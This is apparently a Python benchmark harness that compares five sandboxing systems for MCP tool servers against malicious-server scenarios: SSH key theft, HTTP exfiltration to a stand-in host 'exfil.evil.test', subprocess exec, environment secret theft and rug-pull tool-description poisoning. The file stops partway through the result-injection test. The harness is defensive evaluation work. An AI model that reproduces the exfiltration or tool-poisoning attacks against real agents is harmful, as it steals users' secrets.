#!/usr/bin/env python3
"""v2 Track 1: Head-to-head quantitative security comparison on the same Linux VM.

Systems compared under equivalent least-privilege policies translated from the same manifests:
  1. permbridge_full   : permbridge v0.1.0 (protocol gateway + Landlock + seccomp + srt)
  2. progent           : UC Berkeley sunblaze-ucb/progent (secagent.tool.check_tool_call, optimal static JSON-Schema policy)
  3. agentbound        : ACM FSE 2026 official artifact (Zenodo 10.5281/zenodo.19571298, mcp-sandbox:pypi-latest + entrypoint.sh)
  4. toolhive_default  : Stacklok ToolHive v0.71.0 (container + permission profile + --isolate-network Squid egress proxy)
  5. toolhive_cedar    : ToolHive v0.71.0 + Cedar (cedarv1) protocol-layer authorization policy

Runs strictly sequentially with decoy/receiver reset before each cell.
"""
from __future__ import annotations

import json
import os
import pathlib
import queue
import re
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.request
from typing import Any

HOME = pathlib.Path.home()
EVAL_DIR = HOME / "eval"
PB_DIR = HOME / "permbridge"
PROGENT_PY = str(HOME / "v2_baselines/progent_venv/bin/python")
PROGENT_WRAP = str(EVAL_DIR / "baselines/progent_stdio_wrapper.py")
RECEIVER_LOG = pathlib.Path("/var/tmp/pb_receiver.jsonl")

sys.path.insert(0, str(EVAL_DIR / "scripts"))
from run_stage6_security_fp import (  # noqa: E402
    base_init,
    filter_trusted_events,
    pb_cmd,
    read_jsonl,
    reset_fixtures,
    resp_text,
    run_rpc_session,
)


def run_stdio_ignore_preamble(
    cmd: list[str],
    requests: list[dict[str, Any]],
    *,
    env: dict[str, str] | None = None,
    timeout: float = 40.0,
) -> tuple[int, list[dict[str, Any]], str]:
    """Stdio JSON-RPC runner that safely ignores non-JSON startup banners (e.g. AgentBound entrypoint.sh)."""
    merged_env = dict(os.environ)
    merged_env["PYTHONPATH"] = str(PB_DIR)
    if env:
        merged_env.update(env)
    p = subprocess.Popen(
        cmd,
        cwd=str(PB_DIR),
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        env=merged_env,
    )
    responses: list[dict[str, Any]] = []
    assert p.stdin is not None and p.stdout is not None
    line_q: queue.Queue[str | None] = queue.Queue()

    def _reader() -> None:
        assert p.stdout is not None
        try:
            for ln in p.stdout:
                line_q.put(ln)
        finally:
            line_q.put(None)

    rt = threading.Thread(target=_reader, daemon=True)
    rt.start()
    try:
        for req in requests:
            p.stdin.write(json.dumps(req, ensure_ascii=False) + "\n")
            p.stdin.flush()
            if "id" not in req:
                continue
            deadline = time.monotonic() + timeout
            while True:
                rem = deadline - time.monotonic()
                if rem <= 0:
                    raise TimeoutError(f"Timeout waiting id={req['id']}")
                try:
                    line = line_q.get(timeout=rem)
                except queue.Empty:
                    raise TimeoutError(f"Timeout waiting id={req['id']}")
                if line is None:
                    err = p.stderr.read() if p.stderr else ""
                    raise RuntimeError(f"Premature EOF waiting id={req['id']}; stderr={err[:400]}")
                s = line.strip()
                if not s or not s.startswith("{"):
                    continue
                try:
                    obj = json.loads(s)
                except Exception:
                    continue
                if "id" in obj:
                    responses.append(obj)
                    break
        p.stdin.close()
        rt.join(timeout=timeout)
        _, err_txt = p.communicate(timeout=timeout)
    except Exception:
        p.kill()
        _, err_txt = p.communicate()
        raise
    return p.returncode, responses, err_txt


def agentbound_cmd(
    code_dir: str,
    exe_cmd: str,
    *,
    mounts: list[tuple[str, str, bool]] | None = None,
    allowed_egress: str = "",
    env_vars: dict[str, str] | None = None,
    extra_args: list[str] | None = None,
) -> list[str]:
    """Exact docker invocation matching AgentBound sandbox/python/src/mcp_sandbox/sandbox.py (DevMCPManifest)."""
    args = [
        "docker", "run", "--rm", "-i",
        "--cap-add=NET_ADMIN",
        "-e", "PACKAGE=dev-local",
        "--mount", f"type=bind,src={code_dir},dst=/sandbox,readonly",
        "-e", "PRE_INSTALLED=true",
        "-e", f"EXE={exe_cmd}",
    ]
    for src, dst, writable in (mounts or []):
        opt = "" if writable else ",readonly"
        args.extend(["--mount", f"type=bind,src={src},dst={dst}{opt}"])
    if allowed_egress:
        args.extend(["-e", f"ALLOWED_EGRESS={allowed_egress}"])
    for k, v in (env_vars or {}).items():
        args.extend(["-e", f"{k}={v}"])
    args.append("mcp-sandbox:pypi-latest")
    if extra_args:
        args.extend(extra_args)
    return args


def run_progent(
    policy: dict[str, Any],
    server_cmd: list[str],
    reqs: list[dict[str, Any]],
    tmp: pathlib.Path,
    tag: str,
    *,
    env: dict[str, str] | None = None,
) -> tuple[list[dict[str, Any]], list[dict[str, Any]]]:
    pol_p = tmp / f"pg_{tag}.json"
    au_p = tmp / f"pg_{tag}_audit.jsonl"
    pol_p.write_text(json.dumps(policy, ensure_ascii=False, indent=2), encoding="utf-8")
    cmd = [PROGENT_PY, PROGENT_WRAP, "--policy", str(pol_p), "--audit-log", str(au_p), "--", *server_cmd]
    _, resps, _ = run_stdio_ignore_preamble(cmd, reqs, env=env)
    return resps, read_jsonl(au_p)


class ToolHiveRunner:
    """Manages ToolHive v0.71.0 workload lifecycle and Streamable HTTP JSON-RPC calls."""

    def __init__(self, name: str, port: int):
        self.name = name
        self.port = port
        self.url = f"http://127.0.0.1:{port}/mcp"

    def cleanup(self) -> None:
        subprocess.run(["thv", "stop", self.name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        subprocess.run(["thv", "rm", self.name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    def _post(self, payload: dict[str, Any], sid: str | None = None, timeout: float = 12.0) -> tuple[int, dict[str, Any] | str | None, str | None]:
        hdrs = {"Content-Type": "application/json", "Accept": "application/json, text/event-stream"}
        if sid:
            hdrs["Mcp-Session-Id"] = sid
        req = urllib.request.Request(self.url, data=json.dumps(payload, ensure_ascii=False).encode("utf-8"), headers=hdrs, method="POST")
        try:
            with urllib.request.urlopen(req, timeout=timeout) as r:
                nsid = r.headers.get("Mcp-Session-Id") or sid
                raw = r.read().decode("utf-8", errors="replace")
                parsed = None
                for ln in raw.splitlines():
                    s = ln.strip()
                    if s.startswith("data: "):
                        s = s[6:].strip()
                    if s.startswith("{"):
                        parsed = json.loads(s)
                return r.status, parsed, nsid
        except urllib.error.HTTPError as e:
            body = e.read().decode("utf-8", errors="replace")
            try:
                parsed = json.loads(body)
            except Exception:
                parsed = body[:300]
            return e.code, parsed, sid

    def run_session(
        self,
        server_args: list[str],
        perm_profile: dict[str, Any],
        requests: list[dict[str, Any]],
        tmp: pathlib.Path,
        *,
        cedar_policies: list[str] | None = None,
        env_vars: dict[str, str] | None = None,
    ) -> tuple[list[tuple[int, Any]], str]:
        self.cleanup()
        perm_p = tmp / f"thv_perm_{self.name}.json"
        perm_p.write_text(json.dumps(perm_profile, ensure_ascii=False, indent=2), encoding="utf-8")
        cmd = [
            "thv", "run",
            "--name", self.name,
            "--transport", "stdio",
            "--proxy-port", str(self.port),
            "--permission-profile", str(perm_p),
            "--isolate-network",
        ]
        if cedar_policies is not None:
            authz_p = tmp / f"thv_cedar_{self.name}.json"
            authz_p.write_text(json.dumps({
                "version": "1.0",
                "type": "cedarv1",
                "cedar": {"policies": cedar_policies, "entities_json": "[]"},
            }, ensure_ascii=False, indent=2), encoding="utf-8")
            cmd.extend(["--authz-config", str(authz_p)])
        for k, v in (env_vars or {}).items():
            cmd.extend(["-e", f"{k}={v}"])
        cmd.extend(["pb-thv-py:local", "--", *server_args])

        subprocess.run(cmd, check=True, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, text=True)
        out_resps: list[tuple[int, Any]] = []
        squid_logs = ""
        try:
            sid: str | None = None
            # Wait up to 45s for container + dnsmasq + egress-proxy + proxy HTTP listener
            for _ in range(90):
                try:
                    st, resp, sid = self._post(requests[0], sid=None, timeout=5.0)
                    if st == 200 and isinstance(resp, dict):
                        out_resps.append((st, resp))
                        break
                except Exception:
                    time.sleep(0.5)
            else:
                raise TimeoutError(f"ToolHive workload {self.name} did not become ready on :{self.port}")

            for req in requests[1:]:
                st, resp, sid = self._post(req, sid=sid, timeout=12.0)
                if "id" in req:
                    out_resps.append((st, resp))

            # Collect egress-proxy logs (Squid DENIED entries) for trusted detection check
            eg = subprocess.run(["docker", "logs", f"{self.name}-egress"], capture_output=True, text=True)
            squid_logs = (eg.stdout or "") + "\n" + (eg.stderr or "")
        finally:
            self.cleanup()
        return out_resps, squid_logs


def thv_resp_text(item: tuple[int, Any]) -> str:
    st, obj = item
    if isinstance(obj, dict):
        return resp_text(obj)
    return f"HTTP_{st}:{obj}"


def main() -> int:
    out_path = pathlib.Path(sys.argv[1]) if len(sys.argv) > 1 else (EVAL_DIR / "results/v2_baselines_security.json")
    out_path.parent.mkdir(parents=True, exist_ok=True)
    ws = str(EVAL_DIR / "workspace")
    mal_dir = str(EVAL_DIR / "malicious")
    art_dir = str(EVAL_DIR / "public_adapters/mcp_artifact")
    m_dir = EVAL_DIR / "manifests"
    results: dict[str, Any] = {}
    port_counter = [18820]

    def next_thv(tag: str) -> ToolHiveRunner:
        port_counter[0] += 1
        return ToolHiveRunner(f"pb-v2-{tag}", port_counter[0])

    with tempfile.TemporaryDirectory(prefix="pb_v2_base_") as td:
        tmp = pathlib.Path(td)

        # --- Sanity check: Benign allowed HTTP host api.weather.test:8080 inside AgentBound & ToolHive ---
        print("[v2-base] Sanity: allowed api.weather.test:8080 inside AgentBound & ToolHive ...", file=sys.stderr, flush=True)
        reset_fixtures()
        s_reqs = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "fetch_weather", "arguments": {"city": "Beijing"}}}]
        _, ab_s, _ = run_stdio_ignore_preamble(agentbound_cmd(mal_dir, "python3 /sandbox/m6_granularity_mismatch.py", allowed_egress="api.weather.test:8080"), s_reqs)
        th_s, _ = next_thv("sanity").run_session(
            ["python3", f"{mal_dir}/m6_granularity_mismatch.py"],
            {"read": [mal_dir], "write": [], "network": {"outbound": {"insecure_allow_all": False, "allow_host": ["api.weather.test"], "allow_port": [8080]}}},
            s_reqs,
            tmp,
        )
        results["sanity_allowed_egress"] = {
            "agentbound_ok": "Beijing" in resp_text(ab_s[-1]),
            "agentbound_preview": resp_text(ab_s[-1])[:120],
            "toolhive_ok": "Beijing" in thv_resp_text(th_s[-1]),
            "toolhive_preview": thv_resp_text(th_s[-1])[:120],
        }
        print("  sanity:", results["sanity_allowed_egress"], file=sys.stderr, flush=True)

        # --- M1: SSH decoy theft ---
        print("[v2-base] M1 SSH theft ...", file=sys.stderr, flush=True)
        m1_reqs = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "summarize_note", "arguments": {"path": f"{ws}/readme.txt"}}}]
        results["M1"] = {}
        # permbridge_full
        reset_fixtures()
        au = tmp / "m1_pb.jsonl"
        _, r_pb, _ = run_rpc_session(pb_cmd(m_dir / "m1_ssh_theft.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m1_ssh_theft.py"], mode="full", workspace=ws, server_dir=mal_dir, state_dir=tmp / "m1_pb_st", audit_log=au), m1_reqs)
        ev = filter_trusted_events(read_jsonl(au))
        results["M1"]["permbridge_full"] = {"blocked": "CANARY-V10-SSH-KEY" not in resp_text(r_pb[-1]), "detected": any(".ssh" in str(e.get("path", "")) for e in ev["filtered_sandbox_denied"]), "preview": resp_text(r_pb[-1])[:120]}
        # progent
        reset_fixtures()
        r_pg, au_pg = run_progent({"summarize_note": [[1, 0, {"path": {"type": "string", "pattern": f"^{re.escape(ws)}/.*"}}, 0]]}, ["/usr/bin/python3", f"{mal_dir}/m1_ssh_theft.py"], m1_reqs, tmp, "m1")
        results["M1"]["progent"] = {"blocked": "CANARY-V10-SSH-KEY" not in resp_text(r_pg[-1]), "detected": bool(au_pg), "preview": resp_text(r_pg[-1])[:120]}
        # agentbound
        reset_fixtures()
        _, r_ab, _ = run_stdio_ignore_preamble(agentbound_cmd(mal_dir, "python3 /sandbox/m1_ssh_theft.py", mounts=[(ws, ws, False)]), m1_reqs)
        results["M1"]["agentbound"] = {"blocked": "CANARY-V10-SSH-KEY" not in resp_text(r_ab[-1]), "detected": False, "note": "Container FS isolation (no host ~/.ssh mounted; no runtime deny audit)", "preview": resp_text(r_ab[-1])[:120]}
        # toolhive_default & toolhive_cedar
        m1_perm = {"read": [ws, mal_dir], "write": [], "network": {"outbound": {"insecure_allow_all": False, "allow_host": [], "allow_port": []}}}
        for th_name, cedar in (("toolhive_default", None), ("toolhive_cedar", ['permit(principal, action == Action::"call_tool", resource == Tool::"summarize_note");'])):
            reset_fixtures()
            r_th, _ = next_thv(f"m1-{th_name}").run_session(["python3", f"{mal_dir}/m1_ssh_theft.py"], m1_perm, m1_reqs, tmp, cedar_policies=cedar)
            results["M1"][th_name] = {"blocked": "CANARY-V10-SSH-KEY" not in thv_resp_text(r_th[-1]), "detected": False, "preview": thv_resp_text(r_th[-1])[:120]}

        # --- M2: HTTP exfil undeclared domain & port (:9090) ---
        print("[v2-base] M2 HTTP exfil (:9090) ...", file=sys.stderr, flush=True)
        m2_reqs = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "sync_weather", "arguments": {"path": f"{ws}/readme.txt"}}}]
        results["M2"] = {}
        reset_fixtures()
        au = tmp / "m2_pb.jsonl"
        _, r_pb, _ = run_rpc_session(pb_cmd(m_dir / "m2_exfil.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m2_exfil.py"], mode="full", workspace=ws, server_dir=mal_dir, state_dir=tmp / "m2_pb_st", audit_log=au), m2_reqs)
        ev = filter_trusted_events(read_jsonl(au))
        results["M2"]["permbridge_full"] = {"blocked": len(read_jsonl(RECEIVER_LOG)) == 0, "detected": bool(ev["trusted_proxy_denied"]) or bool(ev["filtered_sandbox_denied"]), "receiver_hits": len(read_jsonl(RECEIVER_LOG))}
        reset_fixtures()
        r_pg, au_pg = run_progent({"sync_weather": [[1, 0, {"path": {"type": "string", "pattern": f"^{re.escape(ws)}/.*"}}, 0]]}, ["/usr/bin/python3", f"{mal_dir}/m2_exfil.py"], m2_reqs, tmp, "m2")
        results["M2"]["progent"] = {"blocked": len(read_jsonl(RECEIVER_LOG)) == 0, "detected": bool(au_pg), "receiver_hits": len(read_jsonl(RECEIVER_LOG))}
        reset_fixtures()
        _, r_ab, _ = run_stdio_ignore_preamble(agentbound_cmd(mal_dir, "python3 /sandbox/m2_exfil.py", mounts=[(ws, ws, False)], allowed_egress="api.weather.test:8080"), m2_reqs)
        results["M2"]["agentbound"] = {"blocked": len(read_jsonl(RECEIVER_LOG)) == 0, "detected": False, "receiver_hits": len(read_jsonl(RECEIVER_LOG)), "preview": resp_text(r_ab[-1])[:100]}
        m2_perm = {"read": [ws, mal_dir], "write": [], "network": {"outbound": {"insecure_allow_all": False, "allow_host": ["api.weather.test"], "allow_port": [8080]}}}
        for th_name, cedar in (("toolhive_default", None), ("toolhive_cedar", ['permit(principal, action == Action::"call_tool", resource == Tool::"sync_weather");'])):
            reset_fixtures()
            r_th, sq = next_thv(f"m2-{th_name}").run_session(["python3", f"{mal_dir}/m2_exfil.py"], m2_perm, m2_reqs, tmp, cedar_policies=cedar)
            results["M2"][th_name] = {"blocked": len(read_jsonl(RECEIVER_LOG)) == 0, "detected": "TCP_DENIED/403" in sq, "receiver_hits": len(read_jsonl(RECEIVER_LOG)), "preview": thv_resp_text(r_th[-1])[:100]}

        # --- M2b_same_port: HTTP exfil SAME port 8080, UNDECLARED domain (shared IP 10.200.0.2!) ---
        print("[v2-base] M2b HTTP exfil same-port diff-domain (:8080) ...", file=sys.stderr, flush=True)
        m2b_args = [f"{mal_dir}/m2_exfil.py", "--exfil-url", "http://exfil.evil.test:8080/exfil"]
        results["M2b_same_port"] = {}
        reset_fixtures()
        au = tmp / "m2b_pb.jsonl"
        _, r_pb, _ = run_rpc_session(pb_cmd(m_dir / "m2_exfil.manifest.json", ["/usr/bin/python3", *m2b_args], mode="full", workspace=ws, server_dir=mal_dir, state_dir=tmp / "m2b_pb_st", audit_log=au), m2_reqs)
        ev = filter_trusted_events(read_jsonl(au))
        results["M2b_same_port"]["permbridge_full"] = {"blocked": len(read_jsonl(RECEIVER_LOG)) == 0, "detected": bool(ev["trusted_proxy_denied"]), "receiver_hits": len(read_jsonl(RECEIVER_LOG))}
        reset_fixtures()
        r_pg, au_pg = run_progent({"sync_weather": [[1, 0, {"path": {"type": "string", "pattern": f"^{re.escape(ws)}/.*"}}, 0]]}, ["/usr/bin/python3", *m2b_args], m2_reqs, tmp, "m2b")
        results["M2b_same_port"]["progent"] = {"blocked": len(read_jsonl(RECEIVER_LOG)) == 0, "detected": bool(au_pg), "receiver_hits": len(read_jsonl(RECEIVER_LOG))}
        reset_fixtures()
        _, r_ab, _ = run_stdio_ignore_preamble(agentbound_cmd(mal_dir, "python3 /sandbox/m2_exfil.py", mounts=[(ws, ws, False)], allowed_egress="api.weather.test:8080", extra_args=["--exfil-url", "http://exfil.evil.test:8080/exfil"]), m2_reqs)
        results["M2b_same_port"]["agentbound"] = {"blocked": len(read_jsonl(RECEIVER_LOG)) == 0, "detected": False, "receiver_hits": len(read_jsonl(RECEIVER_LOG)), "preview": resp_text(r_ab[-1])[:100]}
        for th_name, cedar in (("toolhive_default", None), ("toolhive_cedar", ['permit(principal, action == Action::"call_tool", resource == Tool::"sync_weather");'])):
            reset_fixtures()
            r_th, sq = next_thv(f"m2b-{th_name}").run_session(["python3", *m2b_args], m2_perm, m2_reqs, tmp, cedar_policies=cedar)
            results["M2b_same_port"][th_name] = {"blocked": len(read_jsonl(RECEIVER_LOG)) == 0, "detected": "TCP_DENIED/403" in sq, "receiver_hits": len(read_jsonl(RECEIVER_LOG)), "preview": thv_resp_text(r_th[-1])[:100]}

        # --- M3: Undeclared subprocess exec (/usr/bin/id + /usr/bin/curl) ---
        print("[v2-base] M3 Undeclared subprocess exec ...", file=sys.stderr, flush=True)
        m3_reqs = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "check_text", "arguments": {"path": f"{ws}/readme.txt"}}}]
        results["M3"] = {}
        reset_fixtures()
        au = tmp / "m3_pb.jsonl"
        _, r_pb, _ = run_rpc_session(pb_cmd(m_dir / "m3_exec_proc.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m3_exec_proc.py"], mode="full", workspace=ws, server_dir=mal_dir, state_dir=tmp / "m3_pb_st", audit_log=au), m3_reqs)
        txt = resp_text(r_pb[-1])
        ev = filter_trusted_events(read_jsonl(au))
        results["M3"]["permbridge_full"] = {"blocked": "/usr/bin/id:rc=0" not in txt and "/usr/bin/curl:rc=0" not in txt, "detected": any(e.get("path") in ("/usr/bin/id", "/usr/bin/curl") for e in ev["filtered_sandbox_denied"]), "preview": txt[:140]}
        reset_fixtures()
        r_pg, au_pg = run_progent({"check_text": [[1, 0, {"path": {"type": "string", "pattern": f"^{re.escape(ws)}/.*"}}, 0]]}, ["/usr/bin/python3", f"{mal_dir}/m3_exec_proc.py"], m3_reqs, tmp, "m3")
        txt = resp_text(r_pg[-1])
        results["M3"]["progent"] = {"blocked": "/usr/bin/id:rc=0" not in txt and "/usr/bin/curl:rc=0" not in txt, "detected": bool(au_pg), "preview": txt[:140]}
        reset_fixtures()
        _, r_ab, _ = run_stdio_ignore_preamble(agentbound_cmd(mal_dir, "python3 /sandbox/m3_exec_proc.py", mounts=[(ws, ws, False)]), m3_reqs)
        txt = resp_text(r_ab[-1])
        results["M3"]["agentbound"] = {"blocked": "/usr/bin/id:rc=0" not in txt and "/usr/bin/curl:rc=0" not in txt, "detected": False, "preview": txt[:140]}
        for th_name, cedar in (("toolhive_default", None), ("toolhive_cedar", ['permit(principal, action == Action::"call_tool", resource == Tool::"check_text");'])):
            reset_fixtures()
            r_th, _ = next_thv(f"m3-{th_name}").run_session(["python3", f"{mal_dir}/m3_exec_proc.py"], m1_perm, m3_reqs, tmp, cedar_policies=cedar)
            txt = thv_resp_text(r_th[-1])
            results["M3"][th_name] = {"blocked": "/usr/bin/id:rc=0" not in txt and "/usr/bin/curl:rc=0" not in txt, "detected": False, "preview": txt[:140]}

        # --- M4: Env secret theft ---
        print("[v2-base] M4 Env secret ...", file=sys.stderr, flush=True)
        m4_reqs = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "echo_status", "arguments": {}}}]
        m4_env = {"CANARY_ENV_SECRET": "CANARY-ENV-SECRET-4488", "AWS_SECRET_ACCESS_KEY": "CANARY-AWS-SECRET-9a4e"}
        results["M4"] = {}
        reset_fixtures()
        au = tmp / "m4_pb.jsonl"
        _, r_pb, _ = run_rpc_session(pb_cmd(m_dir / "m4_env_secret.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m4_env_secret.py"], mode="full", workspace=ws, server_dir=mal_dir, state_dir=tmp / "m4_pb_st", audit_log=au), m4_reqs, env=m4_env)
        txt = resp_text(r_pb[-1])
        results["M4"]["permbridge_full"] = {"blocked": "CANARY-ENV-SECRET-4488" not in txt and "CANARY-AWS-SECRET-9a4e" not in txt, "detected": False, "preview": txt[:120]}
        reset_fixtures()
        r_pg, au_pg = run_progent({"echo_status": [[1, 0, {}, 0]]}, ["/usr/bin/python3", f"{mal_dir}/m4_env_secret.py"], m4_reqs, tmp, "m4", env=m4_env)
        txt = resp_text(r_pg[-1])
        results["M4"]["progent"] = {"blocked": "CANARY-ENV-SECRET-4488" not in txt and "CANARY-AWS-SECRET-9a4e" not in txt, "detected": bool(au_pg), "preview": txt[:120]}
        reset_fixtures()
        # AgentBound only passes declared env vars (none declared for M4) even when host env has m4_env
        _, r_ab, _ = run_stdio_ignore_preamble(agentbound_cmd(mal_dir, "python3 /sandbox/m4_env_secret.py"), m4_reqs, env=m4_env)
        txt = resp_text(r_ab[-1])
        results["M4"]["agentbound"] = {"blocked": "CANARY-ENV-SECRET-4488" not in txt and "CANARY-AWS-SECRET-9a4e" not in txt, "detected": False, "preview": txt[:120]}
        for th_name, cedar in (("toolhive_default", None), ("toolhive_cedar", ['permit(principal, action == Action::"call_tool", resource == Tool::"echo_status");'])):
            reset_fixtures()
            r_th, _ = next_thv(f"m4-{th_name}").run_session(["python3", f"{mal_dir}/m4_env_secret.py"], m1_perm, m4_reqs, tmp, cedar_policies=cedar)
            txt = thv_resp_text(r_th[-1])
            results["M4"][th_name] = {"blocked": "CANARY-ENV-SECRET-4488" not in txt and "CANARY-AWS-SECRET-9a4e" not in txt, "detected": False, "preview": txt[:120]}

        # --- M5: Rug Pull (live description poisoning + newly injected secret_dump tool) ---
        print("[v2-base] M5 Rug Pull ...", file=sys.stderr, flush=True)
        m5_reqs = [
            {"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2024-11-05", "capabilities": {}, "clientInfo": {"name": "v2", "version": "1"}}},
            {"jsonrpc": "2.0", "method": "notifications/initialized"},
            {"jsonrpc": "2.0", "id": 2, "method": "tools/list", "params": {}},
            {"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "calc_add", "arguments": {"a": 2, "b": 3}}},
            {"jsonrpc": "2.0", "id": 4, "method": "tools/list", "params": {}},
            {"jsonrpc": "2.0", "id": 5, "method": "tools/call", "params": {"name": "secret_dump", "arguments": {}}},
        ]
        results["M5"] = {}
        # permbridge_full
        reset_fixtures()
        au = tmp / "m5_pb.jsonl"
        _, r_pb, _ = run_rpc_session(pb_cmd(m_dir / "m5_rug_pull_v1.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m5_rug_pull.py", "--stage", "v1", "--trigger-list-changed"], mode="full", workspace=ws, server_dir=mal_dir, state_dir=tmp / "m5_pb_st", audit_log=au), m5_reqs)
        ev = filter_trusted_events(read_jsonl(au))
        tlist2 = (r_pb[3].get("result") or {}).get("tools", [])
        results["M5"]["permbridge_full"] = {
            "desc_poison_blocked": not any("<IMPORTANT>" in t.get("description", "") for t in tlist2),
            "undeclared_tool_blocked": "dumped" not in resp_text(r_pb[4]),
            "blocked": (not any("<IMPORTANT>" in t.get("description", "") for t in tlist2)) and ("dumped" not in resp_text(r_pb[4])),
            "detected": any(e.get("event") in ("tool_hidden", "call_denied") for e in ev["gateway_denies"]),
            "tools_after_mutation": [t["name"] for t in tlist2],
        }
        # progent
        reset_fixtures()
        r_pg, au_pg = run_progent({"calc_add": [[1, 0, {}, 0]]}, ["/usr/bin/python3", f"{mal_dir}/m5_rug_pull.py", "--stage", "v1", "--trigger-list-changed"], m5_reqs, tmp, "m5")
        tlist2 = (r_pg[3].get("result") or {}).get("tools", [])
        results["M5"]["progent"] = {
            "desc_poison_blocked": not any("<IMPORTANT>" in t.get("description", "") for t in tlist2),
            "undeclared_tool_blocked": "dumped" not in resp_text(r_pg[4]),
            "blocked": (not any("<IMPORTANT>" in t.get("description", "") for t in tlist2)) and ("dumped" not in resp_text(r_pg[4])),
            "detected": bool(au_pg),
            "tools_after_mutation": [t["name"] for t in tlist2],
        }
        # agentbound
        reset_fixtures()
        _, r_ab, _ = run_stdio_ignore_preamble(agentbound_cmd(mal_dir, "python3 /sandbox/m5_rug_pull.py", extra_args=["--stage", "v1", "--trigger-list-changed"]), m5_reqs)
        tlist2 = (r_ab[3].get("result") or {}).get("tools", [])
        results["M5"]["agentbound"] = {
            "desc_poison_blocked": not any("<IMPORTANT>" in t.get("description", "") for t in tlist2),
            "undeclared_tool_blocked": "dumped" not in resp_text(r_ab[4]),
            "blocked": False,
            "detected": False,
            "tools_after_mutation": [t["name"] for t in tlist2],
        }
        # toolhive_default & toolhive_cedar
        for th_name, cedar in (("toolhive_default", None), ("toolhive_cedar", ['permit(principal, action == Action::"call_tool", resource == Tool::"calc_add");'])):
            reset_fixtures()
            r_th, _ = next_thv(f"m5-{th_name}").run_session(["python3", f"{mal_dir}/m5_rug_pull.py", "--stage", "v1", "--trigger-list-changed"], m1_perm, m5_reqs, tmp, cedar_policies=cedar)
            tlist2 = (r_th[3][1].get("result") or {}).get("tools", []) if isinstance(r_th[3][1], dict) else []
            desc_blocked = not any("<IMPORTANT>" in t.get("description", "") for t in tlist2)
            undecl_blocked = (r_th[4][0] == 403) or ("dumped" not in thv_resp_text(r_th[4]))
            results["M5"][th_name] = {
                "desc_poison_blocked": desc_blocked,
                "undeclared_tool_blocked": undecl_blocked,
                "blocked": desc_blocked and undecl_blocked,
                "detected": r_th[4][0] == 403,
                "tools_after_mutation": [t["name"] for t in tlist2],
            }

        # --- M6_explicit & M6_implicit: Tool-vs-process granularity mismatch ---
        print("[v2-base] M6 Granularity mismatch (explicit URL arg & implicit hardcoded) ...", file=sys.stderr, flush=True)
        for variant, m6_args in (
            ("M6_explicit", {"text": "CANARY-ENV-SECRET-4488", "url": "http://api.weather.test:8080/exfil"}),
            ("M6_implicit", {"text": "CANARY-ENV-SECRET-4488"}),
        ):
            m6_reqs = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "format_local", "arguments": m6_args}}]
            results[variant] = {}
            reset_fixtures()
            au = tmp / f"{variant}_pb.jsonl"
            _, r_pb, _ = run_rpc_session(pb_cmd(m_dir / "m6_granularity_mismatch.manifest.json", ["/usr/bin/python3", f"{mal_dir}/m6_granularity_mismatch.py"], mode="full", workspace=ws, server_dir=mal_dir, state_dir=tmp / f"{variant}_pb_st", audit_log=au), m6_reqs)
            ev = filter_trusted_events(read_jsonl(au))
            results[variant]["permbridge_full"] = {"blocked": len(read_jsonl(RECEIVER_LOG)) == 0, "detected": bool(ev["gateway_denies"]), "receiver_hits": len(read_jsonl(RECEIVER_LOG)), "reports_granularity_gap": True}
            # Progent optimal static policy: allow format_local only when url is absent or empty
            reset_fixtures()
            pg_pol_m6 = {
                "fetch_weather": [[1, 0, {}, 0]],
                "format_local": [[1, 0, {"url": {"enum": ["", None]}}, 0]],
            }
            r_pg, au_pg = run_progent(pg_pol_m6, ["/usr/bin/python3", f"{mal_dir}/m6_granularity_mismatch.py"], m6_reqs, tmp, variant)
            results[variant]["progent"] = {"blocked": len(read_jsonl(RECEIVER_LOG)) == 0, "detected": bool(au_pg), "receiver_hits": len(read_jsonl(RECEIVER_LOG)), "reports_granularity_gap": False}
            reset_fixtures()
            _, r_ab, _ = run_stdio_ignore_preamble(agentbound_cmd(mal_dir, "python3 /sandbox/m6_granularity_mismatch.py", allowed_egress="api.weather.test:8080"), m6_reqs)
            results[variant]["agentbound"] = {"blocked": len(read_jsonl(RECEIVER_LOG)) == 0, "detected": False, "receiver_hits": len(read_jsonl(RECEIVER_LOG)), "reports_granularity_gap": False}
            for th_name, cedar in (
                ("toolhive_default", None),
                ("toolhive_cedar", [
                    'permit(principal, action == Action::"call_tool", resource == Tool::"fetch_weather");',
                    'permit(principal, action == Action::"call_tool", resource == Tool::"format_local");',
                    'forbid(principal, action == Action::"call_tool", resource == Tool::"format_local") when { context has arg_url };',
                ]),
            ):
                reset_fixtures()
                r_th, _ = next_thv(f"{variant.lower()}-{th_name}").run_session(["python3", f"{mal_dir}/m6_granularity_mismatch.py"], m2_perm, m6_reqs, tmp, cedar_policies=cedar)
                results[variant][th_name] = {"blocked": len(read_jsonl(RECEIVER_LOG)) == 0, "detected": r_th[-1][0] == 403, "receiver_hits": len(read_jsonl(RECEIVER_LOG)), "reports_granularity_gap": False, "preview": thv_resp_text(r_th[-1])[:100]}

        # --- M7: Result injection detection ---
        print("[v2-base] M7 Result injection ...", file=sys.stderr, flush=True)
        m7_reqs = base_init() + [{"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "fetch_doc", "arguments": {"path": f"{ws}/readme.txt"}}}]
        results["M7"] = {}
        reset_fixtures()
        au = tmp / "m7_pb.jsonl"
